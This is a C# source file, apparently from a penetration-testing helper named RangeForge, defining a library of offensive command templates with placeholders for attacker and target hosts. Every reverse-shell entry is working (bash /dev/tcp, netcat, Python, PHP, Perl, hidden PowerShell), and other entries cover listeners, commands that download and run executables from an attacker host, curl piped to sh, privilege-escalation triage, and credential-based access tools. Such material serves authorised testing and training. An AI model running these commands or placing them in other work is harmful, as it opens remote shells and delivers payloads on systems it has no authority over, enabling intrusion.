namespace RangeForge.App.Services;

/// <summary>A command/payload template. Placeholders {LHOST} {LPORT} {RHOST} {TARGET} are substituted.</summary>
public sealed record Payload(string Category, string Name, string Template);

/// <summary>Built-in library of common offensive-security commands with variable substitution.</summary>
public static class PayloadLibrary
{
    public static readonly List<Payload> All = new()
    {
        // ---- Reverse shells ----
        new("Reverse Shell", "Bash /dev/tcp", "bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1"),
        new("Reverse Shell", "Bash (base64, paste-safe)", "echo 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1' | base64"),
        new("Reverse Shell", "nc mkfifo", "rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {LHOST} {LPORT} >/tmp/f"),
        new("Reverse Shell", "nc -e", "nc {LHOST} {LPORT} -e /bin/bash"),
        new("Reverse Shell", "Python3", "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{LHOST}\",{LPORT}));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call([\"/bin/bash\",\"-i\"])'"),
        new("Reverse Shell", "PHP", "php -r '$s=fsockopen(\"{LHOST}\",{LPORT});exec(\"/bin/sh -i <&3 >&3 2>&3\");'"),
        new("Reverse Shell", "Perl", "perl -e 'use Socket;$i=\"{LHOST}\";$p={LPORT};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'"),
        new("Reverse Shell", "PowerShell (Windows target)", "powershell -nop -w hidden -c \"$c=New-Object Net.Sockets.TCPClient('{LHOST}',{LPORT});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sby=([Text.Encoding]::ASCII).GetBytes($sb2);$s.Write($sby,0,$sby.Length);$s.Flush()}\""),

        // ---- Listeners (run on your attack box) ----
        new("Listener", "netcat", "nc -lvnp {LPORT}"),
        new("Listener", "rlwrap netcat", "rlwrap nc -lvnp {LPORT}"),
        new("Listener", "pwncat-cs", "pwncat-cs -lp {LPORT}"),
        new("Listener", "metasploit multi/handler", "msfconsole -q -x \"use exploit/multi/handler;set payload linux/x64/shell_reverse_tcp;set LHOST {LHOST};set LPORT {LPORT};run\""),

        // ---- Shell stabilisation ----
        new("Shell Upgrade", "Python PTY", "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'"),
        new("Shell Upgrade", "Full TTY (after Ctrl-Z)", "stty raw -echo; fg   # then: export TERM=xterm; stty rows 38 cols 116"),

        // ---- File transfer ----
        new("File Transfer", "Python HTTP server (attacker)", "python3 -m http.server {LPORT}"),
        new("File Transfer", "wget (victim)", "wget http://{LHOST}:{LPORT}/FILE -O /tmp/FILE"),
        new("File Transfer", "curl (victim)", "curl http://{LHOST}:{LPORT}/FILE -o /tmp/FILE"),
        new("File Transfer", "SMB server (attacker)", "impacket-smbserver share $(pwd) -smb2support"),
        new("File Transfer", "certutil (Windows victim)", "certutil -urlcache -split -f http://{LHOST}:{LPORT}/FILE.exe C:\\Windows\\Temp\\FILE.exe"),
        new("File Transfer", "PowerShell download (victim)", "powershell -c \"Invoke-WebRequest http://{LHOST}:{LPORT}/FILE.exe -OutFile FILE.exe\""),
        new("File Transfer", "nc send (attacker)", "nc -lvnp {LPORT} < FILE"),
        new("File Transfer", "nc receive (victim)", "nc {LHOST} {LPORT} > FILE"),

        // ---- Enumeration / priv-esc (run on victim) ----
        new("Priv-Esc", "Linux quick triage", "id;sudo -l;uname -a;hostname;ip a"),
        new("Priv-Esc", "SUID binaries", "find / -perm -4000 -type f 2>/dev/null"),
        new("Priv-Esc", "Writable dirs", "find / -writable -type d 2>/dev/null"),
        new("Priv-Esc", "linpeas (from attacker)", "curl http://{LHOST}:{LPORT}/linpeas.sh | sh"),
        new("Priv-Esc", "winPEAS (from attacker)", "certutil -urlcache -f http://{LHOST}:{LPORT}/winPEASx64.exe wp.exe & wp.exe"),
        new("Priv-Esc", "Windows quick triage", "whoami /priv & systeminfo & net user"),

        // ---- Access to the target ----
        new("Access", "SSH to target", "ssh USER@{TARGET}"),
        new("Access", "smbclient list", "smbclient -L //{TARGET}/ -N"),
        new("Access", "crackmapexec smb", "crackmapexec smb {TARGET} -u USER -p PASS"),
        new("Access", "evil-winrm", "evil-winrm -i {TARGET} -u USER -p PASS"),
    };

    public static string Render(string template, string lhost, string lport, string rhost)
        => template
            .Replace("{LHOST}", string.IsNullOrWhiteSpace(lhost) ? "LHOST" : lhost)
            .Replace("{LPORT}", string.IsNullOrWhiteSpace(lport) ? "LPORT" : lport)
            .Replace("{RHOST}", string.IsNullOrWhiteSpace(rhost) ? "RHOST" : rhost)
            .Replace("{TARGET}", string.IsNullOrWhiteSpace(rhost) ? "TARGET" : rhost);
}
